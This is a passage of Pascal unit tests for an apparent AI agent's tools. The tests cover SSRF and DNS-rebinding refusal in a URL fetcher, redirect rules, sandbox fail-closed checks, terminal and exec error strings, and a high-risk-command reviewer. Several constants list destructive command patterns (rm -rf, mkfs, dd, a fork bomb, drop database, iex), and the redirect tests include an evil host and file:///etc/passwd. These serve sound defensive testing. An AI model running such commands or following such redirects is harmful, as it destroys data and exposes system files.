      CheckTrue(Pos('non-public', string(Res.Error)) > 0,
        'named ssrf reason, got=' + Copy(string(Res.Error), 1, 120));
      CheckEqual(0, GFetchFakeObj.Calls, 'transport never contacted');
      CheckTrue(GK3ResolveCalls > 0, 'resolver consulted');

      { 解析失败/空结果：fail-closed，同样不触传输。 }
      GK3ResolveCalls := 0;
      SetFetchResolver(@K3ResolveFail);
      TryJsonParse('{"url":"https://rebind.example/y"}', Doc);
      Input := Doc.Root;
      CheckFalse(ToolFetchUrl(Ctx, Input, Res), 'dns failure refused');
      CheckTrue(Pos('resolved', string(Res.Error)) > 0,
        'named dns reason, got=' + Copy(string(Res.Error), 1, 120));
      CheckEqual(0, GFetchFakeObj.Calls, 'transport untouched on dns failure');

      { 字面量内网：不查 DNS 直接拒（快拒先于解析）。 }
      GK3ResolveCalls := 0;
      SetFetchResolver(@K3ResolvePublic);
      TryJsonParse('{"url":"https://10.0.0.5/z"}', Doc);
      Input := Doc.Root;
      CheckFalse(ToolFetchUrl(Ctx, Input, Res), 'literal intranet refused');
      CheckEqual(0, GK3ResolveCalls, 'literal never consults resolver');
      CheckEqual(0, GFetchFakeObj.Calls, 'transport untouched on literal');

      { 正控：公网解析放行，传输恰一次。 }
      GK3ResolveCalls := 0;
      TryJsonParse('{"url":"https://rebind.example/ok"}', Doc);
      Input := Doc.Root;
      CheckTrue(ToolFetchUrl(Ctx, Input, Res), 'public resolution allowed');
      CheckEqual(1, GFetchFakeObj.Calls, 'transport called once');

      { 生产 runtime 走胖桥（RegistryFindInvoke），不是窄签名直调：
        旧注册把 TToolContext 当 TNetCtx 调用，裁决面读成空表，所有
        allowlist 放行都变成 empty allowlist 拒绝。 }
      CheckTrue(RegisterPhase3Tools, 'phase3 tools registered');
      Fat := RegistryFindInvoke(TOOL_FETCHURL);
      CheckTrue(Assigned(Fat), 'fat bridge present');
      TryJsonParse('{"url":"https://rebind.example/fat"}', Doc);
      Input := Doc.Root;
      CheckTrue(Fat(Ctx, Input, Res), 'fat bridge carries net allowlist');
      CheckEqual(2, GFetchFakeObj.Calls, 'fat bridge reached transport');
    finally
      SetFetchResolver(@K3ResolvePublic);
      SetFetchTransportFactory(nil);
    end;
  finally
    Hold := nil;
    GFetchFake := nil;
    GFetchFakeObj := nil;
  end;
end;

procedure TestR931FetchRedirectSameHostOnly;
begin
  CheckEqual(Ord(rdFollow), Ord(FetchRedirectPolicy('GET',
    'https://example.com/a', 'https://example.com/b', 302, 0)),
    'same host follows');
  CheckEqual(Ord(rdFollow), Ord(FetchRedirectPolicy('GET',
    'http://example.com/a', 'https://example.com/b', 301, 0)),
    'http upgrade follows');
  CheckEqual(Ord(rdStop), Ord(FetchRedirectPolicy('GET',
    'https://example.com/a', 'https://evil.example/b', 302, 0)),
    'cross host stops');
  CheckEqual(Ord(rdStop), Ord(FetchRedirectPolicy('GET',
    'https://example.com/a', 'http://example.com/b', 302, 0)),
    'https downgrade stops');
  CheckEqual(Ord(rdStop), Ord(FetchRedirectPolicy('GET',
    'https://example.com/a', 'http://evil.example/b', 302, 0)),
    'cross host + downgrade stops');
  CheckEqual(Ord(rdStop), Ord(FetchRedirectPolicy('GET',
    'https://example.com/a', 'https://example.com/b', 302, kFetchRedirectMax)),
    'redirect budget exhausted stops');
  CheckEqual(Ord(rdStop), Ord(FetchRedirectPolicy('GET',
    'https://example.com/a', 'file:///etc/passwd', 302, 0)),
    'non-http target stops');
end;

procedure TestR931FetchRedirectDnsRecheck;
begin
  { 同 host 也不能免检：首跳后 DNS 改指私网必须停（grok 每跳复检同义）。 }
  SetFetchResolver(@K3ResolvePrivate);
  try
    CheckEqual(Ord(rdStop), Ord(FetchRedirectPolicy('GET',
      'https://example.com/a', 'https://example.com/b', 302, 0)),
      'same host but now private stops');
  finally
    SetFetchResolver(@K3ResolvePublic);
  end;
  SetFetchResolver(@K3ResolveFail);
  try
    CheckEqual(Ord(rdStop), Ord(FetchRedirectPolicy('GET',
      'https://example.com/a', 'https://example.com/b', 302, 0)),
      'same host but unresolvable stops');
  finally
    SetFetchResolver(@K3ResolvePublic);
  end;
end;

{ K4-2：不可用后端 fail-closed——bwrap 缺席时沙箱请求具名拒绝，不静默直跑。
  覆盖策略（本机 bwrap 可用，故拒绝分支恒需构造）：PATH 遮蔽子进程断言
  TryLookPath 失败路径；PATH 恢复后父进程断言真 bwrap 仍可用（防遮蔽泄漏）。
  TryLookPath 经 EnvironmentVariables 快照读 PATH（platform_env_set 生效，
  实证：遮蔽后拒绝分支命中）。 }
procedure TestK4SandboxUnavailableRefuses;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  OldPath: string;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.Sandbox := SpecFromPolicy(PolicyForProfile(sbpWorkspace, '/tmp', ''));
  CheckFalse(IsEmptySandboxSpec(Ctx.Sandbox), 'assembled spec non-empty');
  TryJsonParse('{"command":"/bin/echo hi"}', Doc);
  Input := Doc.Root;
  OldPath := string(platform_env_get_str('PATH'));
  platform_env_set('PATH', '/nonexistent-k4');
  try
    CheckFalse(ToolExec(Ctx, Input, Res), 'unavailable refuses');
    CheckTrue(Pos('bwrap unavailable', string(Res.Error)) > 0, 'named refusal, got=' +
      Copy(string(Res.Error), 1, 120));
  finally
    platform_env_set('PATH', PAnsiChar(AnsiString(OldPath)));
  end;
  CheckTrue(BwrapAvailable, 'PATH restored, bwrap still available');
end;

{ K2.1: JSON 标量单源等价（4 旧名语义：串/整/布尔缺字段坏类型 → 默认；文本入口） }
procedure TestK21JsonScalarSingleSource;
var
  Doc: IJsonDocument;
  V: TJsonValue;
  S: string;
  Ok: Boolean;
  N: Int64;
  B: Boolean;
begin
  TryJsonParse('{"s":"x","n":7,"b":true,"w":"not-int"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  V := Doc.Root;
  CheckEqual('x', JsonScalarStr(V, 's', 'd'), 'str hit');
  CheckEqual('d', JsonScalarStr(V, 'missing', 'd'), 'str default');
  CheckEqual('d', JsonScalarStr(V, 'n', 'd'), 'str wrong kind');
  CheckEqual(Int64(7), JsonScalarInt(V, 'n', 0), 'int hit');
  CheckEqual(Int64(9), JsonScalarInt(V, 'missing', 9), 'int default');
  CheckEqual(Int64(9), JsonScalarInt(V, 'w', 9), 'int wrong kind');
  CheckTrue(JsonScalarBool(V, 'b', False), 'bool hit');
  CheckFalse(JsonScalarBool(V, 'missing', False), 'bool default');
  CheckTrue(JsonScalarBool(V, 's', True), 'bool wrong kind default');
  Ok := TryJsonScalarStr('{"k":"v"}', 'k', S);
  CheckTrue(Ok and (S = 'v'), 'text hit');
  CheckFalse(TryJsonScalarStr('not json', 'k', S), 'text bad json');
  CheckFalse(TryJsonScalarStr('{"k":1}', 'k', S), 'text wrong kind');
  CheckFalse(TryJsonScalarStr('', 'k', S), 'text empty');
  { 旧名一行转发：行为与单源一致 }
  CheckEqual(JsonScalarStr(V, 's', 'd'), StrField(V, 's', 'd'), 'StrField parity');
  CheckEqual('', GetStrField(V, 'missing'), 'GetStrField default');
  CheckEqual(JsonScalarInt(V, 'n', 0), NumField(V, 'n', 0), 'NumField parity');
  N := NumField(V, 'n', 0);
  B := BoolField(V, 'b', False);
  CheckTrue((N = 7) and B, 'fetch/search helpers parity');
end;

procedure TestK3FetchRegistered;
var
  Spec: TToolSpec;
begin
  ClearTools;
  try
    CheckTrue(RegisterPhase3Tools, 'register phase3');
    CheckTrue(FindToolSpec('FetchUrl', Spec), 'spec registered');
    CheckEqual(Ord(pcNet), Ord(Spec.Class_), 'pcNet class');
    CheckFalse(Spec.Capabilities.Parallel, 'net serial');
    CheckTrue(Spec.Capabilities.IsReadOnly, 'readonly');
  finally
    ClearTools;
  end;
end;

{ K12 close: 域归一原子（www/大小写/尾缀收敛；坏条整批失败无部分）。 }
procedure TestK12DomainsAtomic;
var
  NA, NE: TStringArray;
begin
  CheckEqual('example.com', FetchNormalizeDomain('  WWW.Example.COM./ '), 'normalize');
  CheckEqual('example.com', SearchNormalizeDomain('www.example.com/'), 'search forwards');
  CheckTrue(FetchDomainsNormalizeAtomic(
    TStringArray.Create('Example.COM', 'docs.rs'),
    TStringArray.Create('Evil.com/'), NA, NE), 'atomic ok');
  CheckEqual(2, Length(NA), 'allowed kept');
  CheckEqual(1, Length(NE), 'excluded kept');
  CheckFalse(FetchDomainsNormalizeAtomic(
    TStringArray.Create('///'), nil, NA, NE), 'bad entry fails batch');
  CheckEqual(0, Length(NA), 'fail closed no partial');
end;

{ K12 close: DNS 后验（字面量快拒 + allow_local 仅显式回环；公名解出私网仍拒）。 }
procedure TestK12DnsPostcheck;
begin
  CheckFalse(FetchDnsPostcheckAllows('10.0.0.5', [], False), 'literal fast reject');
  CheckFalse(FetchDnsPostcheckAllows('10.0.0.5', [], True), 'literal non-explicit still reject');
  CheckTrue(FetchDnsPostcheckAllows('localhost', [], True), 'explicit localhost with flag');
  CheckFalse(FetchDnsPostcheckAllows('localhost', [], False), 'explicit without flag reject');
  CheckTrue(FetchDnsPostcheckAllows('example.com', ['93.184.216.34'], False), 'public resolves pass');
  CheckFalse(FetchDnsPostcheckAllows('example.com', [], False), 'no ips fail closed');
  CheckFalse(FetchDnsPostcheckAllows('example.com', ['10.0.0.5'], False), 'public to private reject');
  CheckFalse(FetchDnsPostcheckAllows('example.com', ['127.0.0.1'], True), 'public to loopback still reject');
  CheckTrue(FetchDnsPostcheckAllows('localhost', ['127.0.0.1'], True), 'explicit to loopback passes');
  CheckFalse(FetchDnsPostcheckAllows('localhost', ['10.0.0.5'], True), 'explicit to private still reject');
  CheckTrue(SearchWebGateAllows('localhost', ['127.0.0.1'], True), 'search forwards gate');
end;

{ K12 close: TTL 缓存（完整内联可缓存；截断/产物永不缓存；过期失效；满逐出最旧）。 }
procedure TestK12Cache;
var
  C: TFetchCache;
  B: string;
begin
  C := FetchCacheInit(60, 2);
  CheckTrue(FetchCacheShouldCache(False, False), 'complete inline caches');
  CheckFalse(FetchCacheShouldCache(True, False), 'truncated never caches');
  CheckFalse(FetchCacheShouldCache(False, True), 'artifact never caches');
  FetchCachePut(C, 'https://a/', 'hello', False, False, 1000);
  CheckTrue(FetchCacheGet(C, 'https://a/', 2000, B) and (B = 'hello'), 'hit in ttl');
  CheckFalse(FetchCacheGet(C, 'https://a/', 70000, B), 'expired');
  FetchCachePut(C, 'https://b/', 'trunc', True, False, 2000);
  CheckFalse(FetchCacheGet(C, 'https://b/', 2500, B), 'truncated not stored');
  FetchCachePut(C, 'https://b/', 'b', False, False, 2000);
  FetchCachePut(C, 'https://c/', 'c', False, False, 3000);
  FetchCachePut(C, 'https://d/', 'd', False, False, 4000);
  CheckFalse(FetchCacheGet(C, 'https://a/', 4500, B), 'oldest evicted');
  CheckTrue(FetchCacheGet(C, 'https://d/', 4500, B), 'newest kept');
end;

{ K12 close: 溢出分流（截断或超预算即产物；否则内联）。 }
procedure TestK12Spill;
begin
  CheckTrue(FetchOverflowToArtifact(100, 10, False), 'over budget spills');
  CheckFalse(FetchOverflowToArtifact(5, 10, False), 'in budget inline');
  CheckTrue(FetchOverflowToArtifact(5, 10, True), 'truncated spills');
end;

{ T2 fixture 固化：相对 CWD 改为相对仓根（保证 make 与直跑一致）。 }
function FixtureImageDir: string;
var
  D: string;
begin
  D := RepoRootDir;
  if D = '' then
    Exit('tests/tools/fixtures/image');
  Result := PathJoin(D, 'tests/tools/fixtures/image');
end;

{ K13 close: 五级门（固件： sniff/allow/probe/上限/转码；阈值单源；L4 纯谓词）。 }
procedure TestK13Gates;
var
  D: TBytes;
  V: TImageInspectVerdict;
  Detail: string;
begin
  CheckEqual(16777216, kImageMaxPixels, '16MP bomb limit');
  CheckTrue(Pos('png', ImageGateThresholdsText) > 0, 'thresholds list allow-list');
  CheckTrue(ImageAllowListed(ifPng), 'png allowed');
  CheckFalse(ImageAllowListed(ifQoi), 'qoi denied');
  CheckTrue(ImagePixelsExceedsCap(5000, 5000), '25MP exceeds');
  CheckFalse(ImagePixelsExceedsCap(100, 100), 'small passes');
  CheckTrue(ImagePixelsExceedsCap(0, 10), 'invalid fails closed');
  D := ReadFile(PathJoinN([FixtureImageDir, 'valid.png']));
  CheckTrue(ImageInspectBytes(D, V, Detail) and (V = iivOk), 'valid png ok, got=' + Detail);
end;

{ R709: 阈值文面单源 + 16MP整界钉住（纯面直测零 IO；文面改IntToStr拼装后逐字不变） }
procedure TestK13GateThresholdsSingleSource;
begin
  CheckTrue(Pos(IntToStr(kImageMaxPromptChars), ImageGateThresholdsText) > 0,
    'prompt cap single-sourced');
  CheckTrue(Pos('1..' + IntToStr(kImageMaxCount), ImageGateThresholdsText) > 0,
    'count cap single-sourced');
  CheckFalse(ImagePixelsExceedsCap(4096, 4096), 'exact 16MP passes');
  CheckTrue(ImagePixelsExceedsCap(4097, 4096), 'cap+1 refused');
  CheckTrue(ImagePixelsExceedsCap(-1, 100), 'negative fail-closed');
end;

{ R712：终端未知会话文案单源（本单元一处手写；纯面全串钉住 + 真路等值）。 }
procedure TestTerminalUnknownSessionSingleSource;
var
  Text: string;
  Ok: Boolean;
begin
  CheckEqual('unknown session: t-missing', TerminalUnknownSessionText('t-missing'), 'pure single-source');
  CheckFalse(RunTerminal('{"op":"read","id":"t-missing"}', True, Text, Ok), 'missing session refused');
  CheckFalse(Ok, 'not ok');
  CheckTrue(Pos(TerminalUnknownSessionText('t-missing'), Text) > 0, 'wire contains single-source');
end;

{ R716：终端未知 op 文案单源（入口白名单拒 + 尾 unreachable 兜底同词消费；改词即本腿红；
  纯面全串钉住 + 真路含入落面等值；首跑即绿属钉住）。 }
procedure TestTerminalUnknownOpSingleSource;
var
  Text: string;
  Ok: Boolean;
begin
  CheckEqual('unknown op (create|write|read|resize|kill|snapshot): frobnicate',
    TerminalUnknownOpText('frobnicate'), 'pure single-source');
  CheckFalse(RunTerminal('{"op":"frobnicate","id":"t-missing"}', True, Text, Ok), 'unknown op refused');
  CheckFalse(Ok, 'not ok');
  CheckTrue(Pos(TerminalUnknownOpText('frobnicate'), Text) > 0, 'wire contains single-source');
end;

procedure TestTerminalStateSingleSource;
begin
  CheckEqual('starting', kTermStateStartingText, 'const single-source');
  CheckEqual('running', kTermStateRunningText, 'const single-source');
  CheckEqual('exited', kTermStateExitedText, 'const single-source');
  CheckEqual('killed', kTermStateKilledText, 'const single-source');
  CheckEqual('failed', kTermStateFailedText, 'const single-source');
  CheckEqual('unknown', kTermStateUnknownText, 'const single-source');
  CheckEqual(kTermStateRunningText, TerminalStateName(tsRunning), 'func consumes leaf');
end;

procedure TestTerminalMissingFieldSingleSource;
begin
  CheckEqual('missing required field: ', kTermMissingFieldPrefix, 'const single-source');
  CheckEqual('missing required field: id', TerminalMissingFieldText('id'), 'pure single-source');
  CheckEqual('missing required field: data', TerminalMissingFieldText('data'), 'pure single-source');
end;

procedure TestTerminalSessionExistsSingleSource;
begin
  CheckEqual('session already exists: ', kTermSessionExistsPrefix, 'const single-source');
  CheckEqual('session already exists: t-1', TerminalSessionExistsText('t-1'), 'pure single-source');
end;

procedure TestTerminalCreateGuardSingleSource;
begin
  CheckEqual('terminal table full (32)', kTermTableFullText, 'const single-source');
  CheckEqual(kTermTableFullText, TerminalTableFullText, 'func consumes leaf');
  CheckEqual('terminal create refused: no sandbox spec (fail-closed)', kTermCreateRefusedText, 'const single-source');
  CheckEqual(kTermCreateRefusedText, TerminalCreateRefusedText, 'func consumes leaf');
end;

procedure TestTerminalOpFailedSingleSource;
begin
  CheckEqual('terminal create failed: ', kTermCreateFailedPrefix, 'const single-source');
  CheckEqual('terminal write failed: ', kTermWriteFailedPrefix, 'const single-source');
  CheckEqual('terminal read failed', kTermReadFailedText, 'const single-source');
  CheckEqual('terminal resize failed: ', kTermResizeFailedPrefix, 'const single-source');
  CheckEqual('terminal create failed: boom', TerminalCreateFailedText('boom'), 'pure single-source');
  CheckEqual('terminal write failed: boom', TerminalWriteFailedText('boom'), 'pure single-source');
  CheckEqual(kTermReadFailedText, TerminalReadFailedText, 'func consumes leaf');
  CheckEqual('terminal resize failed: boom', TerminalResizeFailedText('boom'), 'pure single-source');
end;

procedure TestTerminalJsonKeysSingleSource;
begin
  CheckEqual('id', kTermKeyId, 'const single-source');
  CheckEqual('cursor', kTermKeyCursor, 'const single-source');
  CheckEqual('state', kTermKeyState, 'const single-source');
  CheckEqual('written', kTermKeyWritten, 'const single-source');
  CheckEqual('expired', kTermKeyExpired, 'const single-source');
  CheckEqual('data', kTermKeyData, 'const single-source');
  CheckEqual('exit_code', kTermKeyExitCode, 'const single-source');
end;

procedure TestTerminalErrSingleSource;
begin
  CheckEqual('terminal: bad size', kTermErrBadSizeText, 'const single-source');
  CheckEqual('terminal: empty session id', kTermErrEmptySessionIdText, 'const single-source');
  CheckEqual('terminal: pump thread failed', kTermErrPumpFailedText, 'const single-source');
  CheckEqual('terminal: closed', kTermErrClosedText, 'const single-source');
  CheckEqual(kTermErrBadSizeText, TerminalErrBadSizeText, 'func consumes leaf');
  CheckEqual(kTermErrEmptySessionIdText, TerminalErrEmptySessionIdText, 'func consumes leaf');
  CheckEqual(kTermErrPumpFailedText, TerminalErrPumpFailedText, 'func consumes leaf');
  CheckEqual(kTermErrClosedText, TerminalErrClosedText, 'func consumes leaf');
end;

procedure TestTerminalOpNamesSingleSource;
begin
  CheckEqual('create', kTermOpCreateText, 'const single-source');
  CheckEqual('write', kTermOpWriteText, 'const single-source');
  CheckEqual('read', kTermOpReadText, 'const single-source');
  CheckEqual('resize', kTermOpResizeText, 'const single-source');
  CheckEqual('kill', kTermOpKillText, 'const single-source');
  CheckEqual('snapshot', kTermOpSnapshotText, 'const single-source');
end;

procedure TestTerminalInputKeysSingleSource;
begin
  CheckEqual('op', kTermInKeyOp, 'const single-source');
  CheckEqual('id', kTermInKeyId, 'const single-source');
  CheckEqual('path', kTermInKeyPath, 'const single-source');
  CheckEqual('cwd', kTermInKeyCwd, 'const single-source');
  CheckEqual('cols', kTermInKeyCols, 'const single-source');
  CheckEqual('rows', kTermInKeyRows, 'const single-source');
  CheckEqual('args', kTermInKeyArgs, 'const single-source');
  CheckEqual('data', kTermInKeyData, 'const single-source');
  CheckEqual('after', kTermInKeyAfter, 'const single-source');
  CheckEqual('max_bytes', kTermInKeyMaxBytes, 'const single-source');
end;

procedure TestExecErrorSingleSource;
begin
  CheckEqual('cancelled', kExecCancelledText, 'const single-source');
  CheckEqual('exec failed: ', kExecFailedPrefix, 'const single-source');
  CheckEqual('exec failed: external: ', kExecFailedExternalPrefix, 'const single-source');
  CheckEqual('exec failed: foreign: ', kExecFailedForeignPrefix, 'const single-source');
  CheckEqual('timed out after ', kExecTimedOutPrefix, 'const single-source');
  CheckEqual('ms', kExecTimedOutSuffix, 'const single-source');
  CheckEqual(kExecCancelledText, ExecCancelledText, 'func consumes leaf');
  CheckEqual('exec failed: boom', ExecFailedText('boom'), 'pure single-source');
  CheckEqual('exec failed: external: EC: boom', ExecFailedExternalText('EC', 'boom'), 'pure single-source');
  CheckEqual('exec failed: foreign: EC: boom', ExecFailedForeignText('EC', 'boom'), 'pure single-source');
  CheckEqual('timed out after 5ms', ExecTimedOutText(5), 'pure single-source');
end;

procedure TestExecCmdValidationSingleSource;
begin
  CheckEqual('missing command', kExecMissingCommandText, 'const single-source');
  CheckEqual(kExecMissingCommandText, ExecMissingCommandText, 'func consumes leaf');
  CheckEqual('denied: command chain not allowed: cc', ExecChainNotAllowedText('cc'), 'pure single-source');
  CheckEqual('invalid command line: cc', ExecInvalidCmdLineText('cc'), 'pure single-source');
  CheckEqual('empty command name', kExecEmptyCommandNameText, 'const single-source');
  CheckEqual(kExecEmptyCommandNameText, ExecEmptyCommandNameText, 'func consumes leaf');
  CheckEqual('command not found: ', kExecCommandNotFoundPrefix, 'const single-source');
  CheckEqual('command not found: foo', ExecCommandNotFoundText('foo'), 'pure single-source');
end;

procedure TestExecReviewerDeniedSingleSource;
begin
  CheckEqual('denied: high-risk command needs reviewer, none bound (D35): ', kExecReviewNeedsReviewerPrefix, 'const single-source');
  CheckEqual('denied: command reviewer unavailable (D35): ', kExecReviewUnavailablePrefix, 'const single-source');
  CheckEqual('denied: command reviewer failed (D35): ', kExecReviewFailedPrefix, 'const single-source');
  CheckEqual('denied: command rejected by reviewer (D35): ', kExecReviewRejectedPrefix, 'const single-source');
  CheckEqual(kExecReviewNeedsReviewerPrefix + 'cc', ExecReviewNeedsReviewerText('cc'), 'pure single-source');
  CheckEqual(kExecReviewUnavailablePrefix + 'cc', ExecReviewUnavailableText('cc'), 'pure single-source');
  CheckEqual(kExecReviewFailedPrefix + 'boom', ExecReviewFailedText('boom'), 'pure single-source');
  CheckEqual(kExecReviewRejectedPrefix + 'cc', ExecReviewRejectedText('cc'), 'pure single-source');
end;

procedure TestExecDeniedLimitSingleSource;
begin
  CheckEqual('denied: ', kExecDeniedPrefix, 'const single-source');
  CheckEqual(kExecDeniedPrefix + ExecLimitDeniedReason('mem', 1), ExecDeniedLimitText('mem', 1), 'pure single-source');
  CheckEqual(kExecDeniedPrefix + ExecLimitDeniedReason('oom', 0), ExecDeniedLimitText('oom', 0), 'pure single-source');
end;

procedure TestExecInKeysSingleSource;
begin
  CheckEqual('command', kExecInKeyCommand, 'const single-source');
  CheckEqual('cmd', kExecInKeyCmd, 'const single-source');
end;

procedure TestExecClsNamesSingleSource;
begin
  CheckEqual('EAccessViolation', kExecClsAccessViolation, 'const single-source');
  CheckEqual('EExternal', kExecClsExternal, 'const single-source');
  CheckEqual('EExternalException', kExecClsExternalException, 'const single-source');
  CheckEqual('EExternal', kExecClsExternalPrefix, 'const single-source');
end;

procedure TestExecWhichKeysSingleSource;
begin
  CheckEqual('mem', kExecWhichMem, 'const single-source');
  CheckEqual('cpu', kExecWhichCpu, 'const single-source');
  CheckEqual('quota', kExecWhichQuota, 'const single-source');
  CheckEqual('oom', kExecWhichOom, 'const single-source');
end;

procedure TestExecOverflowNamesSingleSource;
begin
  CheckEqual('exec-overflow-', kExecOverflowPrefix, 'const single-source');
  CheckEqual('.code888/artifacts', kExecOverflowDir, 'const single-source');
  CheckEqual('.txt', kExecOverflowSuffix, 'const single-source');
end;

procedure TestExecProbeNamesSingleSource;
begin
  CheckEqual('true', kExecProbeTrue, 'const single-source');
  CheckEqual('bwrap', kExecProbeBwrap, 'const single-source');
end;

procedure TestExecVerdictApproveSingleSource;
begin
  CheckEqual('APPROVE', kExecVerdictApprove, 'const single-source');
end;

procedure TestExecRiskRmSingleSource;
begin
  CheckEqual('rm -rf', kExecRiskRmRf, 'const single-source');
  CheckEqual('rm -fr', kExecRiskRmFr, 'const single-source');
end;

procedure TestExecRiskRmRootSingleSource;
begin
  CheckEqual('rm -r /', kExecRiskRmRoot, 'const single-source');
  CheckEqual('rm --recursive', kExecRiskRmRecursive, 'const single-source');
end;

procedure TestExecRiskDiskSingleSource;
begin
  CheckEqual('mkfs', kExecRiskMkfs, 'const single-source');
  CheckEqual('dd ', kExecRiskDd, 'const single-source');
  CheckEqual('of=', kExecRiskDdOf, 'const single-source');
end;

procedure TestExecRiskForkSingleSource;
begin
  CheckEqual(':(){:|:&};:', kExecRiskForkBomb, 'const single-source');
end;

procedure TestExecRiskPowerSingleSource;
begin
  CheckEqual('shutdown', kExecRiskShutdown, 'const single-source');
  CheckEqual('poweroff', kExecRiskPoweroff, 'const single-source');
  CheckEqual('reboot', kExecRiskReboot, 'const single-source');
end;

procedure TestExecRiskDropDbSingleSource;
begin
  CheckEqual('drop database', kExecRiskDropDb, 'const single-source');
end;

procedure TestExecRiskDelSingleSource;
begin
  CheckEqual('del /s', kExecRiskDelS, 'const single-source');
  CheckEqual('del /f', kExecRiskDelF, 'const single-source');
end;

procedure TestExecRiskWinFmtSingleSource;
begin
  CheckEqual('format ', kExecRiskFormat, 'const single-source');
  CheckEqual('remove-item', kExecRiskRemoveItem, 'const single-source');
end;

procedure TestExecRiskInvokeSingleSource;
begin
  CheckEqual('invoke-expression', kExecRiskInvokeExpr, 'const single-source');
  CheckEqual('iex ', kExecRiskIex, 'const single-source');
  CheckEqual('rd /s', kExecRiskRdS, 'const single-source');
end;

procedure TestTerminalCursorSepSingleSource;
begin
  CheckEqual(':', kTermCursorSep, 'const single-source');
end;

procedure TestExecLimitDefaultSingleSource;
begin
  CheckEqual(', 0=default 512MB', kExecLimitDefaultMem, 'const single-source');
  CheckEqual(', 0=default 60s', kExecLimitDefaultCpu, 'const single-source');
  CheckEqual(', 0=off', kExecLimitDefaultQuota, 'const single-source');
  CheckEqual(', 0=inherit', kExecLimitDefaultOom, 'const single-source');
end;

procedure TestExecLimitTailSingleSource;
begin
  CheckEqual('): ', kExecLimitTail, 'const single-source');
end;

procedure TestExecOffloadedHintSingleSource;
begin
  CheckEqual('...[exec output offloaded: ', kExecOffloadedPrefix, 'const single-source');
  CheckEqual(' bytes, full output at ', kExecOffloadedInfix, 'const single-source');
  CheckEqual(']', kExecOffloadedSuffix, 'const single-source');
  CheckEqual('...[exec output offloaded: 8 bytes, full output at a/b.txt]', ExecOffloadedHint(8, 'a/b.txt'), 'pure single-source');
end;

procedure TestExecLandlockFlagSingleSource;
begin
  CheckEqual('--landlock-confine-child', kExecLandlockConfineFlag, 'const single-source');
end;

procedure TestExecLandlockRoSingleSource;
begin
  CheckEqual('1', kExecLandlockRoOn, 'const single-source');
  CheckEqual('0', kExecLandlockRoOff, 'const single-source');
end;

procedure TestToolTerminalNameSingleSource;
begin
  CheckEqual('Terminal', TOOL_TERMINAL, 'const single-source');
end;

procedure TestExecClsSepLenSingleSource;
begin
  CheckEqual(': ', kExecClsSep, 'const single-source');
  CheckEqual(120, kExecSnippetLen, 'const single-source');
end;

procedure TestTerminalCapsSingleSource;
begin
  CheckEqual(32, kTermMaxSessions, 'const single-source');
  CheckEqual(1048576, kTermSpoolCap, 'const single-source');
  CheckEqual(1024, kTermMaxCols, 'const single-source');
  CheckEqual(1024, kTermMaxRows, 'const single-source');
  CheckEqual(1048576, kTermMaxReadBytes, 'const single-source');
end;

{ R815：fs 二进制拒收文面单源（页路 + 全读路两腿同词） }
procedure TestFsBinaryRefusedSingleSource;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir, FilePath: string;
  Ok: Boolean;
begin
  CheckEqual('binary file refused: ', kFsBinaryRefusedPrefix, 'const single-source');
  CheckEqual('binary file refused: note.txt', FsBinaryRefusedText('note.txt'), 'pure single-source');
  TmpDir := MakeTmpDir;
  try
    FilePath := PathJoinN([TmpDir, 'bin3.dat']);
    WriteFileText(FilePath, 'AB' + #0 + 'CD', PermDefault);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"bin3.dat"}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckFalse(Ok, 'full-read leg refused');
    CheckTrue(Pos(FsBinaryRefusedText('bin3.dat'), Res.Error) > 0, 'full-read leg single-source');
    TryJsonParse('{"path":"bin3.dat","offset":1,"limit":1}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckFalse(Ok, 'paged leg refused');
    CheckTrue(Pos(FsBinaryRefusedText('bin3.dat'), Res.Error) > 0, 'paged leg single-source');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ R816：fs 必填字段缺失文面单源（read path + write path + write content 三腿同词） }
procedure TestFsMissingFieldSingleSource;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir: string;
  Ok: Boolean;
begin
  CheckEqual('missing required field: ', kFsMissingFieldPrefix, 'const single-source');
  CheckEqual('missing required field: path', FsMissingFieldText('path'), 'pure single-source');
  CheckEqual('missing required field: content', FsMissingFieldText('content'), 'pure single-source');
  TmpDir := MakeTmpDir;
  try
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckFalse(Ok, 'read leg refused');
    CheckTrue(Pos(FsMissingFieldText('path'), Res.Error) > 0, 'read leg single-source');
    TryJsonParse('{}', Doc);
    Input := Doc.Root;
    Ok := ToolWriteFile(Ctx, Input, Res);
    CheckFalse(Ok, 'write path leg refused');
    CheckTrue(Pos(FsMissingFieldText('path'), Res.Error) > 0, 'write path leg single-source');
    TryJsonParse('{"path":"miss816.txt"}', Doc);
    Input := Doc.Root;
    Ok := ToolWriteFile(Ctx, Input, Res);
    CheckFalse(Ok, 'write content leg refused');
    CheckTrue(Pos(FsMissingFieldText('content'), Res.Error) > 0, 'write content leg single-source');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ R817：flock 拒收文面单源（empty path 两入口 + table full 两入口真路同词；waiters full 前缀钉住） }
procedure TestFlockReasonTextsSingleSource;
var
  Tbl: TPathLockTable;
  Reason: string;
  I: Integer;
  Full: Boolean;
begin
  CheckEqual('path lock: empty path', kFlockEmptyPathReason, 'const single-source');
  CheckEqual('path lock table full: /x', FlockTableFullReason('/x'), 'pure single-source');
  CheckEqual('path lock waiters full: /x', FlockWaitersFullReason('/x'), 'pure single-source');
  Tbl := TPathLockTable.Create;
  try
    { 空路径两入口真路：TryAcquire + Acquire 同词拒绝 }
    CheckEqual(Ord(pldReject), Ord(Tbl.TryAcquire('', plmRead, Reason)), 'try empty path rejects');
    CheckEqual(kFlockEmptyPathReason, Reason, 'try empty path single-source');
    CheckEqual(Ord(pldReject), Ord(Tbl.Acquire('', plmWrite, 0, nil, Reason)), 'acquire empty path rejects');
